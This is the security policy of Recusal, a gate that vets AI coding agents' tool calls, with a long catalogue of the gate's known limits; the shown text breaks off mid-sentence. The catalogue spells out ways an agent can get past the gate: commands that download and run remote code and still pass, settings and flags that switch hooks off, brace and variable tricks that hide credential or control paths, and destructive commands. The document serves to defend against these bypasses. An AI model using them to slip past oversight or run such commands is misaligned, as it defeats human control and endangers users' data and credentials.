# Security Policy

Recusal is a governance tool, so its own integrity matters.

## Reporting a vulnerability

Please report security issues **privately**, through GitHub private vulnerability
reporting: [open a draft advisory](https://github.com/philpaz/recusal/security/advisories/new).
Only the maintainer sees it. Please don't file a public issue. We'll acknowledge the report
and work on a fix before any public disclosure.

**Supported versions:** the latest minor release receives security fixes; anything older is
best-effort. The full policy is in [`STABILITY.md`](STABILITY.md#supported-versions).

## Things worth knowing

- The verdict kernel (`compute_verdict`) has **zero runtime dependencies** and performs
  **no I/O**: it adjudicates evidence you pass in. (The opt-in `AuditLog` writes a log file
  when you give it a path; the kernel itself does not.) Most of the real attack surface is
  in *your* policy and evidence-gathering code, not in Recusal.
- The Claude Code hook **fails closed**: a policy that raises, *or* a malformed / non-object
  `PreToolUse` event, results in a `deny`, not a silent allow. Set `fail_closed=False` only if
  you understand the trade-off.
- `allow_on_pass=True` suppresses Claude Code's permission prompt for *any* call your policy
  passes, including the long tail it has no findings for. Use it only with an allowlist-style
  policy that affirmatively clears each call; otherwise leave it off (the default).
- A `PreToolUse` `deny` is honored even under `bypassPermissions`. Treat your policy as a
  security control and review changes to it, and to the hook settings, with that rigor.
- **Two postures, two claims.** A substring **deny-list** is a baseline: it stops the
  accidental and common cases, but a determined command can be obfuscated past a literal
  matcher and `python script.py` executes code no string check ever reads, never describe
  a deny-list as "cannot be subverted." **Allowlist mode** (default-deny) ships as
  `recusal.claude_code.allowlist_policy`: nothing runs unless affirmatively named, shell
  metacharacters and **bare interpreters** are refused (closing the
  write-a-script-then-run-it bypass; pinned in `tests/test_claude_code_allowlist.py`), and
  it defeats the runtime-constructed names a deny-list cannot. State that posture's claim
  precisely: **within a correctly registered routed tool channel, an unapproved capability
  is refused by default rather than inferred safe.** It says nothing about side channels
  outside that loop, a mis-registered hook, or a bug in your predicates. And read-only
  means *nonmutating*, not authorized for all data: the default-safe tools can still read
  credentials, keys, and regulated data, so add path- and subject-level read rules where
  confidentiality matters. Runnable comparison: [`examples/allowlist_gate.py`](examples/allowlist_gate.py).
  Protect the hook's own config in either posture so an agent cannot disable it. **`safe_binaries`
  must be arg-safe.** The default set is read/inspect tools only; a binary is safe to add
  *only if it cannot execute code, spawn a process, or write a file under any argument*.
  `pytest` (auto-imports `conftest.py`), `mypy` (loads plugins), `rg` (`--pre` spawns a
  command), and `git` (`-c core.pager=` / `alias.x='!sh'`) are deliberately **not** default-safe;
  gate a tool like that with an `allow=` predicate that vets the arguments.
- **The Codex CLI hook sees only the tools Codex routes through `PreToolUse`.** Read from
  Codex's source at `rust-v0.174.0`: shell commands, `apply_patch` file edits (including a patch
  sent through the shell as `apply_patch <<'EOF'`), MCP tools and `spawn_agent` reach it.
  Input written to a shell that is already running (`write_stdin`), code-mode cells, tool
  search and hosted web search do not. Whatever is typed into a running shell therefore runs
  unchecked. Codex keeps a program open for later input only when the call asks for a
  terminal, and the hook is not told whether it did, so the Codex hook refuses starting an
  interactive shell or interpreter either way (a bare `bash`, `python3 -`, `pwsh`, `ssh host`,
  `sudo -i`, `tmux`, `docker exec -it`); the check reads the command's text, and a
  program it does not know, or an option value it reads as a script, can still leave a
  session open. Codex runs a hook only after it is trusted in its hooks
  review, so an untrusted gate never runs, and `codex exec` does not ask; `features.hooks =
  false` in a Codex `config.toml` turns every hook off, which is why the deny-list protects
  `codex/config.toml`, `codex/requirements.toml`, `codex/managed_config.toml` and
  `.codex/hooks`, and Codex's folder written as `$CODEX_HOME` in any of its spellings; it
  also refuses a shell command
  that starts a Codex with its hooks off (`--disable hooks`, `features.hooks=false` or its
  older name `codex_hooks`, `--ignore-user-config`, a `projects` override,
  `--dangerously-bypass-hook-trust`, or another `CODEX_HOME`, or `HOME` on Linux and
  macOS, set for the Codex the same line starts), and `CODEX_HOME` saved for later sessions
  (`setx`, the user's environment, `launchctl setenv`). It reads PowerShell's aliases,
  Windows short names (`CODEX~1`), `.` and `..` folders, NTFS stream names, cmd.exe's `^`
  escape, bash's `$'...'` and brace expansion (a line whose groups would be written out in more
  than 262,144 characters is refused), and wildcards that match a protected folder
  (after `~` or `$HOME` too; a line whose wildcards would read more than 65,536 files and
  folders, or compare more than 1,048,576 names, is refused, as is one that would resolve
  more than 65,536 names, or whose loops would make more than 256 copies of one of its
  readings or a copy longer than 4,096 characters, or whose moves would take more than
  6,000,000 steps to follow (each folder judged, merged, moved from or read from is one;
  steps differ in cost, which is acceptable only because the 30 seconds below are checked
  once more as judging ends; `too_much_work`), and so is a call once its reading from disk
  passes 15 seconds (only the time spent reading from disk counts) or its reading and judging
  pass 30, all its commands together (the 30 seconds are checked at each counted step of the
  reading, between other pieces of the work, and once more as judging ends, so a call that is
  past them is refused, `too_slow_to_judge`,
  whatever was found, and can end later than that: one step can run long, and the clock is
  not looked at between one string of a call and the next, so a call that carries hundreds
  of long strings can take a minute; the work budget stops a line's work early; a line whose
  loop copies cannot all be made within 15 seconds of the call's start is refused as unread;
  on a busy or slower machine a long line of loops can be refused
  where it is read whole at rest), and
  on Codex the gate process, when it reads the call itself and fails closed, as the gate
  `init` writes does, refuses a call whose policy and audit record have not finished in 45
  seconds and ends, inside Codex's 60-second hook limit; it acts between the interpreter's
  steps, so one long call into C code (a regex match, a read from a hung disk) delays it
  until that call returns, and the deny-list keeps each such call short (a command value
  over 4,096 characters is refused before any reading of it; a path or other string is read
  in full, each of its readings worked out once), so a protected name cannot hide behind a
  costly
  read (on a slow disk an ordinary line over a large tree can reach the 15 seconds and be
  refused), and so is one
  under a device path the gate does not read as a drive, such as `\\?\GLOBALROOT\`; a
  wildcard under a network path is not read), each
  beside the line as written, never in its place, and protects the files a shell runs first (`.zshenv`,
  `.bash_profile`, `~/.profile`, `.zprofile`, `.bashrc`, `.zshrc`, `/etc/profile.d/`,
  fish's `config.fish`, the PowerShell profiles by path or as `$PROFILE`, cmd.exe's
  `AutoRun`): Codex runs each command in a login shell
  by default and its shell snapshot reads `.bashrc` and `.zshrc`, so a line written there
  reaches every later command and every later Codex. A line can reach the limit of 65,536
  files and folders without naming many files. A variable at the start of a path that holds a
  wildcard (`$d/*/*/*/*.py`) is read as any folder and as none, and a search pattern in quotes
  that holds escaped stars beside a backtick span or a slash can be read as a path from the top
  of the drive. Whether such a line is refused depends on how many files the drive holds.
  0.23.1 is the same. A startup file named without its
  folder is not recognized when the folder is the working one: `cd && echo x >> .profile`,
  or `config.fish` and `profile.ps1` written from inside their configuration folder (the
  `.bashrc` and `.zshrc` names are recognized anywhere). It reads the paths a PowerShell
  line builds in two ways, each judged beside the line as written: it works out `+`, `-f`,
  `-join`, `-replace`, `[char]` of a number, `.Replace()`, `.ToLower()`, `.ToUpper()`,
  `.Substring()`, `.Remove()`, `.Insert()`, `.Trim()`, `Join-Path`, `[IO.Path]::Combine`,
  `[string]::Concat`, a variable the line sets (also with `+=` in a loop, `New-Variable`,
  `Set-Variable`), an item of `foreach`, `ForEach-Object`, `.ForEach({ })` or `switch`
  (each item in a reading of its own, so the moves of the loop's earlier passes are not in it),
  and `New-Item -Path X -Name Y`; and, whatever was worked out, where the texts written in a
  command (with any of them left out) spell a protected name, that name is judged as a word
  of the command. A string the line may run as a script (`Invoke-Expression`,
  `powershell -Command` or `-EncodedCommand`, `cmd /c`, `[scriptblock]::Create`, the call
  operator) is read as a line of its own, and what `Get-ChildItem` lists is read from the
  folder where the listing is piped to or held for a command that may write (a folder that
  is not there where the gate reads lists the protected names that begin with it). A
  listing of the home folder (`~`, `$HOME`, `$env:USERPROFILE`), of a folder above, or
  made after a change of folder is judged as one of the folder the line runs in, and a
  folder removed with all it holds (`-Recurse` on `Remove-Item` or an alias, also from a
  hashtable written on the line, within the limits below, or as a default; `.Delete(x)`,
  `Delete` named for each
  item with an argument, or `[IO.Directory]::Delete(p, x)`, where `x` is anything but a
  bare `$false` or `0`; a `Delete` method held to be called later; `DeleteFolder`) is
  refused whatever the folder, in the forms the gate reads (the ones it is known not to read
  stand below). It refuses a line past 16 copies from its loops, 64 readings or 16,384
  characters in them,
  256 items,
  64 variables, a 4,096-character value, 16 texts in a form not worked out, brackets 64
  deep, scripts eight strings deep, 64 names spelled, 100,000 steps, 4,096 parts of a
  `-replace` pattern, a width of 4,096 in `-f` or eight assignments one inside another. Not seen in
  PowerShell: letters that are no text of the line (an index or a range, `-split`, a
  property, arithmetic in a `[char]` cast, a method or a `-replace` pattern not worked out)
  where what is left does not spell the name (`sc ('{0}/settings.json' -f '.claude') x` is
  refused); a piece from outside the line (a command's
  output, a file, an environment variable, a variable the line never sets); a script that is
  not a string the line runs (decoded by .NET calls, or written to a file and run later);
  a listing made by anything but `Get-ChildItem`, `Get-Item` or a .NET listing
  (`[IO.Directory]::GetFiles` and its kin): `cmd /c dir`, `forfiles`, `where.exe`,
  `git ls-files`, `Select-String -List`, a COM folder's `Files`, a list read from a file; a
  listing of a folder that is not written on the
  line (held by a variable the line never sets, or asked of .NET); a control folder under
  an ordinary folder of the one a listing with `-Recurse` names (`sub\.git`); a parameter
  that is not written on the line as one (a hashtable given whole to a command that the
  line never sets, builds in steps, copies, casts or nests another in:
  `$h=@{Path='.git';Recurse=$true}; ri @h` is refused;
  and a default set through `$PSDefaultParameterValues` other than `-Recurse`); and what
  lies under an
  item a listing finds, beyond the folders on the way to the one the line runs in. A
  protected path
  spelled in full is refused only where the command is taken for one that writes or
  removes. Beside the commands that is a closed set: a static call on `[IO.File]` or
  `[IO.Directory]` whose method's name begins with `Delete`, `Copy`, `Move`, `Replace`,
  `Create`, `Write`, `Append`, `Encrypt`, `Decrypt`, `Set` or `Open` (not `OpenRead` or
  `OpenText`), `IO.StreamWriter`, `IO.FileStream`, `[IO.Compression.ZipFile]` and Visual
  Basic's two file systems, with the type written in any of the ways a line may write it
  (blanks or an assembly in its brackets, its last name after `using namespace`, made
  from its name, held in a variable the line sets) and a method that is not a word of
  the line taken for a writer; an item's `.Delete()`, `.CopyTo()`, `.MoveTo()`,
  `.Create()`, `.CreateText()`, `.AppendText()`, `.OpenWrite()`, `.Open()`, `.Encrypt()`,
  `.Decrypt()`, `.SetAccessControl()`, `.CreateSubdirectory()` and
  `.CreateAsSymbolicLink()`, also through `.Invoke()`, held, or named to `ForEach-Object`
  (its parameters in any order) or `.ForEach()`; an item's attributes or times set; the
  methods of COM's file system object and shell, `DownloadFile`, `Save`, `SaveAs`,
  `SaveToFile`, and a method reached by reflection or `.PSObject.Methods`;
  `Compress-Archive`, `Expand-Archive`, `Clear-Item` and `Set-Item`; every `Export-` and
  `Save-` command and the other commands, output parameters (`-OutFile`, `-FilePath`,
  `-Destination` and their kin), downloads and programs the README lists under *Other
  ways PowerShell writes*; a command looked up by `Get-Command` and run, or looked up by
  a pattern, a verb or a noun; a hashtable written on the line and given whole to a
  command, read as its parameters; a link made by
  `New-Item` (`Junction`, `SymbolicLink`, `HardLink`, also shortened: `-ItemType J`); and
  `[Environment]::CurrentDirectory` (set by `=`, `+=` or its setter) or
  `[IO.Directory]::SetCurrentDirectory`, read as a
  change of folder. Outside the set, and passed with the path written out: a method of
  any other .NET type or COM object with none of those names, a file's `.Replace()` on an
  item held in a variable or piped, a command the line reaches without naming it (held in
  a variable it never sets, picked out of everything `Get-Command` lists), a program of
  its own that writes what it is given (an unpacker the gate does not read, a compiler's
  `-o`, `reg export`,
  Windows' `replace`), numbers worked out before they are letters, a control folder
  reached another way and written under (a drive mapped onto it by `New-PSDrive` or
  `subst`, a change of folder through `$ExecutionContext.SessionState.Path.SetLocation`, a
  process started in it by `Start-Process -WorkingDirectory`), a listing piped into a
  second `Get-ChildItem` and then into a content writer, a variable set through the
  `variable:` drive, and git's own writes (an output option such as `git archive -o` or
  `git diff --output=`, `git bundle create`, a template copied into `.git/hooks` by
  `git init --template`, `git worktree add` or `git clone` into a control folder). Beyond that it reads
  text: a name built at run time, or one that stands inside an archive or a patch file and not
  on the line, can still reach a protected path, and so can a variable the line never sets read as empty
  inside a path (`> .codex/${u}hooks.json`), a replacing form on a variable set empty
  (`u=; > ${u/#/.codex}/hooks.json`), and a loop inside a loop whose items come from the
  outer loop's. Codex lets the model choose a command's working folder,
  so the hook refuses, in either posture, a call that runs inside `.codex`, `.claude`, `.git`,
  `site-packages`, `dist-packages`, the recusal package, Codex's folder or the gate's virtual
  environment, where a bare file name is a control file, unless it is a read-only tool or a
  shell line that is exactly one `cd`, `pwd`, `ls`, `cat`, `head`, `tail` or `grep` (from
  0.22.2; before, such a line was refused there too). A project hook
  applies to a Codex started in that project; a Codex the agent starts in another folder
  (`codex -C`) loads that folder's hooks, so register with `--scope user` to cover it. In a
  linked git worktree Codex reads project hooks from the root checkout, so `init` refuses a
  project hook there and `doctor` reports one. A team that must not depend on each person's trust step can pin the hook in
  Codex's managed `requirements.toml`. When several hooks run, Codex keeps any one hook's
  refusal, but takes a changed input from whichever hook finishes last; Recusal never changes
  the input, and never sees another hook's change, so a pass covers the input Recusal read,
  not one another hook rewrote. Register no hook that rewrites input beside it. The gate
  starts isolated and without Python's site module (`-I -S`), so no path file (`.pth`) and no
  start-up file runs before it. It finds recusal in its interpreter's own package folders, or
  else in the folder `init` wrote into the gate file. A gate that 0.23.2 or an earlier release
  wrote keeps its start until `recusal init --host codex --repair-launcher`: there a `.pth` file
  in its interpreter's own `site-packages` still runs first, and one that exits 0 turns every
  refusal into a pass. The deny-list refuses writes into `site-packages/`, `dist-packages/` and `pyvenv.cfg`, and the gate it scaffolds also
  refuses writes to the virtual environment running it; an interpreter outside the
  project keeps them out of reach entirely (`init` and `doctor` warn otherwise). A `pip
  install` run by the agent can still add files there. On Windows the registered command is
  PowerShell; under a `cmd` or bash session shell it is a syntax error, and every call is
  refused. The model can name another shell for one command, and the hook is not told which:
  on Windows a line of Codex's `Bash` tool is read for either shell, off Windows as bash's,
  also where Codex's own shell is `pwsh`. `recusal doctor --host
  codex` reads files only, checks `hooks.json` the way Codex parses it (tested against 1,269
  cases recorded from Codex's own reader) and the `config.toml` settings that switch hooks
  off (Python 3.11 and later): the Codex folder's `config.toml` and the profile it selects,
  each `<name>.config.toml` profile file, and the project's `.codex/config.toml`, where Codex
  ignores hook state. It cannot see whether Codex trusts the hook, and does not read a managed
  `requirements.toml` (`allow_managed_hooks_only`), a system `config.toml`, or a
  `.codex/config.toml` in a folder between the project and the repository root.
- **PreToolUse governs tool calls, not every way content enters context.** A direct
  prompt-time `@file` reference can load a file without a `Read` tool event, so it never
  reaches this hook; govern those paths with Claude Code permission rules or separate
  controls.
- **The gate governs tool calls in *this repo*, not the whole machine.** The hook runs under
  a Python interpreter whose `site-packages` and user-site folders may sit outside the repo.
  An actor who can write there can put a trojaned `recusal` distribution in place and controls
  the gate, and the hook's control-path guard does **not** cover paths outside the repo. This is
  the documented scope boundary, not a bug: for stronger isolation run the hook from a
  repo-local virtualenv (its `site-packages` then lives inside the protected tree).
- **How a gate starts, and what it can import (Beta).** A gate that `recusal init` writes or
  repairs, and the plugin's, starts with `-I -S`: Python reads no `PYTHON*` variable, no path
  file (`.pth`) and no start-up file (`sitecustomize`, `usercustomize`), so none of those runs
  before the gate. The gate file finds recusal itself, in the package folders of the Python that
  runs it, and puts nothing on the import path. What follows from that:
  - *recusal has to be installed there as a package.* Where it is missing, damaged or older than
    the gate file, every call is refused. On Claude Code so it is where recusal is installed in
    editable mode or only a path file leads to it. A Codex gate then loads recusal from the
    folder `init` wrote into the gate file, and refuses where it is not there any more;
  - *a gate file can import recusal and Python's standard library, and nothing else.* Where it
    imports another package, or a file or folder beside it has the name of something it
    imports, every call is refused, and the message says which;
  - *a gate from an earlier release, and one you wrote yourself, keeps its own start.* `recusal
    init --repair-launcher` writes the new one into a gate that `init` made, and `recusal doctor`
    says which start a gate has. With the earlier start a path file or a start-up file of the
    interpreter's environment runs before the gate, one of the project's own where the project
    is installed there in editable mode, and the gate does not refuse writing it. To stay clear
    of that without the repair, run the gate from an interpreter the project is not installed
    into.

  With the earlier start, from 0.19.2 on, a file at the repository's root cannot take the place of a module that
  the standard library or an installed package provides: the launcher takes the project
  directory off the import path, and clears `PYTHONPATH`, which can name it too, before it looks
  for an interpreter that has recusal, the hook appends the repo to `sys.path`, behind both, and
  refuses writes into the `recusal/` package. Through 0.19.1 the launcher left that directory
  first. `recusal doctor` names an older launcher and `recusal init --repair-launcher` replaces
  it.
- The hook's command/path checks are primarily **string-based**: a protected path is matched
  on the literal path in the command/tool input. For **tool-based writes** (`Write`/`Edit` and
  arbitrary MCP filesystem tools) there is now a **best-effort `realpath` layer**: the target
  is symlink-resolved and refused if it lands on a protected control path, so the classic
  "innocent name -> protected target" symlink (create `notes.txt` -> `.claude/settings.json`,
  then write `notes.txt`) is caught. Resolution covers a **bare filename with no path
  separator** on the MCP filesystem path too, not only separator-bearing paths, so the two
  write paths (`Write`/`Edit` and MCP) refuse the identical link. It is *best-effort* on purpose: a link that does not exist
  at hook time cannot be resolved, `Bash` command fragments are still matched as strings, and
  an allowlist of writable paths remains the real defense. A command whose *name* is built at
  runtime (hex/char-codes/`eval` of decoded data) is likewise uncatchable by any deny-list;
  both limits are pinned as tests.
- **Some limits of the reading refuse nothing (Beta).** Past most of its limits the gate
  refuses the call. Past some it reads less, says nothing, and the line can pass: the ones we
  know of are here and in the credential rule's list below.
  Read to a limit and refused past it, as not read whole: every value of a line's variable
  and every item of an array is followed, a word in up to 1,024 ways and the words of a line in
  4,096 together, and a name that stands for another name eight steps (`a0=.npmrc; a1=$a0;
  a2=$a1; cat ../$a2`); a command in quotes inside quotes is read to the eighth shell; and a
  line's brace groups are written out in up to 262,144 characters. A harmless line past one of
  these is refused too.
  Certain characters written inside a brace list, a blank or a quoted brace among them, can
  hide a name the gate would otherwise refuse, that of a credential store or of one of the
  gate's own files, where the braces stand inside the name: such a line can pass, as it does
  in 0.23.1, and without the character it is refused.
  A range in braces in the name of one of the gate's own files can hide it too, where that
  file is not there yet. Where the range begins the name of a folder or of the file, it can
  hide it also where the file is there. A credential store's name written so is refused.
  0.23.1 reads these lines the same.
  The check of a write to a secret file by its name, `.env` among them, does not read braces:
  a name written with them can pass, as it does in 0.23.1. Braces in a line are not opened
  where a `protect` or `refuse` entry is looked for: with `infra/` protected,
  `rm {infra,src}/a.tf` passes though `rm infra/a.tf` is refused, and `terraform de{stroy,x}`
  passes an entry that refuses `terraform destroy`. 0.23.1 is the same.
  A variable the line sets is read in its plain forms, not in every form, and that holds for
  the gate's own folders and for credential stores as for a `protect` entry: a line that
  builds such a name up in parts, or sets or changes it in another form, can pass. For the
  gate's own folders and for credential stores 0.23.1 reads these lines the same.
- **A dangerous option is looked for in the words of its command too (Beta).** The checks
  for a destructive command look for its option within 256 characters after it, up to a `;`,
  `|` or `&`. Beside that, the gate splits the line into its commands and their words, as
  bash does, as PowerShell does, or as both do where the line may be for either, and looks
  for the option among the words. So these are refused: `git clean 2>&1 -fdx`, `git clean -e
  'a;b' -fdx`, `find . -exec grep x {} \; -delete`, `Remove-Item 'C:\src\R&D\bin' -Recurse
  -Force`, and an option after a long list of names. The words add refusals and take none
  away. A line that names one of these programs and cannot be split into its words is
  refused, as `words_not_read`. A line that names such a program, `git status` too, inside
  more than six lines given to a shell, each in the next, is refused as `nested_too_deep`.
  These still pass; what each does in a shell is taken from its manual or its parser, not
  from a run:
  - *behind a program the gate does not read as starting another*, where a sign or a
    redirection stands before the option: `command`, `exec`, `timeout`, `stdbuf`, `doas`,
    `setsid`, `coproc`, `parallel`, `busybox`, `docker exec`, `xargs --max-args`, and the
    text given to `eval`, `env -S` or `ssh`. `timeout 5 find . -delete` is refused, and with
    such a sign or redirection it can pass;
  - *in bash*: the option in a variable or a brace list, a sign inside `${ }` (`git clean
    ${x:-y} -fdx` is refused), a quoted sign in a line given to `trap` (`trap "git clean ab
    -fdx" EXIT` is refused), and a here-document given to a shell;
  - *in PowerShell*: an option against a closing bracket that does not begin `-rec` (with a
    blank before it, `Remove-Item 'a;b' (1) -r`, it is refused), something against the end
    of a here-string, an odd quote mark in a here-string, a comment or a name in braces, and
    a command's words given to another. The shapes we found are closed or named here; others
    may remain;
  - *an MCP tool's words given one by one*: they are joined into one line, and a sign inside
    a word ends the command there, so the option after it is not seen (`{"command": ["git",
    "clean", "ab", "-fdx"]}` is refused).

  A control folder is looked for in the whole command: `mv .claude /tmp/x` and `Remove-Item
  .claude` are refused however many names stand before the folder. `git clean` is refused with
  `-f` and without it, and with `-i`, since git asks for `-f` only while a setting of its own is
  on; a dry run without `-f` and a call for its help pass. Switching that setting off
  (`git config clean.requireForce false`) is refused as well.

  What it costs, among harmless lines: a dry run with a long list (`git clean -n ... -fdx`)
  is refused, as the short one was; so is `git reset -- --hard`, where `--hard` names a
  file, and, for an MCP tool or on Codex on Windows, a here-document that only holds such a
  line as text.
- **PowerShell's own quotes, dashes and blanks (Beta).** PowerShell reads a curly quote as a
  quote, a long dash before a name as a dash, and the special blanks as blanks: 29 letters,
  as the parser of Windows PowerShell 5.1 answers and PowerShell 7's source says. A line
  that may be PowerShell's is judged as written and, where nothing refuses it, once more
  with those letters read so: a line of the `PowerShell` tool, of an MCP tool, of Codex on
  Windows, and a bash line that names `pwsh` or `powershell`. They are not read where the
  line makes or decodes one itself (`-EncodedCommand`, a long dash written by its number or
  joined to its name, bash's `$'...'`), where bash starts PowerShell under another name
  (`pwsh7`), in an MCP argument list with no command key or a line under another key, in the
  `refuse` and `protect` settings, and, in the Codex hook on Windows, in its checks of a
  protected folder and of a program left open. A tool of your own that is named `Bash` is
  read as bash's: name one that runs PowerShell `PowerShell`. What it costs: text in single
  quotes that holds a curly apostrophe and names a store, as a commit message may, and a
  dangerous option written with a long dash, are refused for these tools as their plain
  spelling is, and so are bash's own words in those letters on a line that also names `pwsh`
  or `powershell`.
- **A pipe into an interpreter is refused for a list of them, not into any.** A line that
  pipes into `sh`, `bash`, `zsh`, `dash`, `ksh`, `fish`, `pwsh`, `powershell`, `python`,
  `node`, `perl`, `ruby` or `php` is refused. A pipe into a program that is not on this list
  is not refused for that, whatever the program does with what it is given. A download that is
  run with no pipe is not refused for that either: `bash -c "$(curl -fsSL URL)"`,
  `eval "$(curl -s URL)"`, `source <(curl -s URL)` and a file fetched and then run
  (`curl -fsSL URL -o i.sh && sh i.sh`) pass, while `bash <(curl -s URL)` is refused. In
  PowerShell `irm URL | iex` passes, since `iex` is not on the list, and so does
  `iex (irm URL)`. 0.23.1 is the same.
- **The deny-list over-refuses in the safe direction.** Because it strips quotes/backticks
  before matching (so `r""m -rf` can't hide), it also matches a dangerous string that appears
  as *text* rather than a command, e.g. `git commit -m "remove the rm -rf call"` or
  `echo "do not run rm -rf /"` are refused, and a `cp`/`sed -i`/`python -c` that merely
  *reads* a protected path is refused too. This is deliberate: where it cannot tell text
  from a command, the gate fails toward refusal. Rephrase the command, or use allowlist mode
  where reads are
  affirmatively vetted rather than pattern-matched.
- **The credential rule is a rule on names (Beta).** `credential_read` refuses a call in
  which it reads the name of one of 17 default credential stores (the list is `STORES` in
  `recusal/_credentials.py`; the README names them). It judges the text of a shell line and
  the path a file tool is given; it opens no file and lists no folder, and its record holds
  the store's name and the path as written, never a file's contents. Each call is judged by
  two readers, the current one and 0.23.0's (`recusal/_credentials_0230.py`, kept whole), and
  refused when either refuses it; a line said below to pass passes both. The home folder is
  read as `~`, `$HOME`, `${HOME}` (also `${HOME%/}`, `${HOME:-x}`, `${HOME?}` and the other
  forms of `${NAME op ...}`), `$env:USERPROFILE`, `${env:USERPROFILE}`,
  `$($env:USERPROFILE)`, `%USERPROFILE%` (also `%USERPROFILE:~0%` and the other forms of
  `%NAME:...%`), `$env:HOMEDRIVE$env:HOMEPATH`, `%HOMEPATH%`,
  `[Environment]::GetFolderPath('UserProfile')` and `GetEnvironmentVariable('USERPROFILE')`,
  written in full, and through `\\?\`, `//?/`, `\\.\`, `\\?\UNC\localhost\c$`,
  `\\localhost\c$` (and `127.0.0.1`), `FileSystem::`, a `file:///` address (either slash,
  `file:\\\C:\`, with `%xx` decoded) and a trailing `::$DATA` (its `$` escaped too: bash's `\$`, PowerShell's
  `` `$ ``). Another user's home folder is a home folder: bash's `~bob` or `~root`,
  `/home/bob`, `/Users/bob`, `C:\Users\bob`, `/root`, `~/../bob`, a path past a root
  (`/../home/bob`, `C:\..\Users\bob`), and a name read from a folder of home folders
  (`cd /home && tar czf x.tgz bob`, `tar -C /Users -czf x.tgz me`). A relative path, one
  that climbs (`..\..\..\bob`, `git -C ../../../bob/.ssh status`) or not, is read from
  each folder its own command may stand in when it runs, by one rule for a word of the
  line, the folder a move is given, a variable's value and a line held in a word: the
  folder the gate runs in (`/` and `C:\` as the root), and each folder a move before that
  command may have taken the line to, also where one of those moves fails (`cd build; cd
  ..; cat .npmrc` from `~/proj` is read from the home folder too), within the limits
  below. A plain move joined to the command by `&&` has
  happened, so the command is read only where the move went (`cd src && cat
  ../../notes.txt` from `~/proj`), and one joined by `||` has failed, so the command is
  read only where the line stood. A move is plain where it is `cd`, `Set-Location`, `sl`,
  `chdir`, `pushd` or `popd` given at most one folder known from the line: a literal
  relative folder, a drive-absolute folder (on Linux and macOS, an absolute one), `/c/...`
  on Windows, or `~`, given no variable and in no body, loop or line held in a word, where
  the move is the line's first command or each command before it keeps the home folder; a
  move given no folder, to the home folder, likewise. A command keeps the home folder
  where it stands at the line's top level (in no bracket, body or loop), it is written as
  plain text (no redirection, and none of `$`, a backtick, `(`, `)`, `{`, `}`, `@`, `%`, a
  backslash before anything but a letter, a digit, `_`, `.` or `-`, a character past
  printable ASCII, or a quote that joins pieces, as `'en''v:'` and `"en"'v:'` do), its
  program is one of `cd`, `pushd`, `popd`, `Set-Location`, `sl`, `chdir`, `mkdir`, `md`,
  `New-Item`, `ni`, `git`, `echo`, `Write-Host`, `Write-Output`, `true`, `pwd`, `ls`,
  `dir`, `touch`, `npm`, `pnpm`, `yarn`, `npx`, `make`, `cmake`, `ninja`, `python`,
  `python3`, `py`, `pip`, `pip3`, `node`, `cargo`, `go` and `dotnet` as written, it gives
  no variable a value, and no word of it holds `env:`, `variable:`, `function:`,
  `alias:`, `${` with a `=` before its `}`, `$[`, a type's member (`[Environment]::`),
  `PSProvider`, or `HOME`, `USERPROFILE`, `HOMEDRIVE` or `HOMEPATH`, in any case or by a
  wildcard that may match one, on a line that defines no function or alias (`mkdir -p
  ~/proj/build && cd
  ~/proj/build && cmake ..` from `~/proj` passes; `printf x; cd ~/../.. && cat .npmrc`
  and `echo x; export HOME=~/a/b; cd ~/../.. && cat .npmrc` from the home folder are
  read from the home folder as well, and refused). The plain move has no `!` before it,
  and stands on a line that may not replace a move command (a function or an alias by
  its name, `enable -n cd`), names no `CDPATH`, runs no text the gate does not read before
  it and is not cmd's. Any other move joined by `&&` or `||`, a move joined by `;`, a
  line's end, `&` or `|`, one skipped after a command that failed (`make && cd src;
  ...`), and one in a body that may not run (a loop's, an `if`'s, a function's) may
  not have happened: the command is read from the folder the line stood in before the move
  as well. A folder the line stands in only because a move may not have happened, a folder's
  name may be empty, or a folder named when the line runs may lie deeper than one level, is
  one it may stand in: a path read from there is refused for a store it names, never for a
  home folder or a folder of home folders it names whole (`cd build; cd ..; cat .npmrc` from
  `~/proj` is refused; `cd build; cd ../..; cp -r bob /tmp/out` and `cd tools/gen; make; cd
  ../..; git add -A` pass). On Windows a folder whose place the shell
  decides is not known from the line: one written from a root but not from a drive's
  letter (`/`, `\`, `/tmp`, `/usr/local`: on the current drive in PowerShell and cmd,
  where Git Bash places it in Git Bash), `c:` and `c:x` (from drive C's current folder),
  and one written from a drive's letter that climbs (`/c/..`); `/c/x` and `/mnt/c/x` are
  read both as drive C's `x` and as `\c\x` on the drive of each folder the line stands in.
  A move in brackets may stay in them (bash's `( )` keeps it; PowerShell's `(cd ..)` and
  cmd's brackets move the line, and the gate does not know which shell reads it), and a move
  after the command never moves it (`cat
  ../../bob/.npmrc; cd /tmp` is read from where the line began). A move skipped after `||`
  leaves the line where the command before it left it, for certain. A move that only
  climbs (`cd ..`) never fails; a folder that leads to a store the line
  stood in before it stays, as 0.23.0 read it. The moves read are `cd`, `pushd`, `popd`
  (back to where the line's own `pushd` began; bash's `pushd -n DIR` moves nowhere and
  keeps `DIR` for the next `popd`), `cd -` (back to the folder before the line's last
  move; before the line, the home folder, as 0.23.0 read it), `Set-Location`, bash's
  `\cd`, cmd's and PowerShell's `cd..` and `cd\`, a folder worked out when the line runs
  (`cd $d`, a loop's variable among them: one folder below where the line stands, or
  where it stands), and a program's own move, which moves only that program: `git -C`,
  `tar -C`, `make -C`, `env -C`, `sudo -D`, also with the folder glued to the option
  (`env -C/home/me/.aws`, `tar -C../..`: read as the spaced form, and the glued word as
  0.23.0 read it), and robocopy's first folder. A program's words after its own move are
  read where it works and, where they do not climb, where its command stands and each
  folder it moved through, as 0.23.0 read them (`git -C bob status` from `/home` names
  `/home/status`); a climb (`git -C src diff ../../x`) is read only where it works. Each
  word a move is given is a folder it may go to, but a redirection (`2>/dev/null`,
  `> $null`, `*>$null`, `<in`), its stream and its file: `sl ~\.aws -EA Stop` may go
  to `~\.aws`. A move's folder is read as the policy reads a line: in each spelling of
  its start below (`file:///`, `\\?\`), `$PWD`, `$(pwd)`, `%CD%` and `(Get-Location)` as
  the folder the line stands in, and a drive's relative path as the relative path. A move
  in a loop's body, a function's, braces' or an alias's value may run more often than it
  is written: each command from it on is read from the folders its moves reach too, and,
  where every move there climbs, from every folder above (not so a loop's own word in the
  path or the move: see what is not read, below). Those folders above are guesses,
  and so are the folders a loop's moves reach that lead to no store, and every folder a
  function's, braces' or an alias's moves reach, until a command calls it. A path read
  from a guess is refused for a store it names, never for a home folder it names whole,
  and a later move is followed from a guess once, and only into a folder that may lead to
  a store. A function's body is read where each command that may
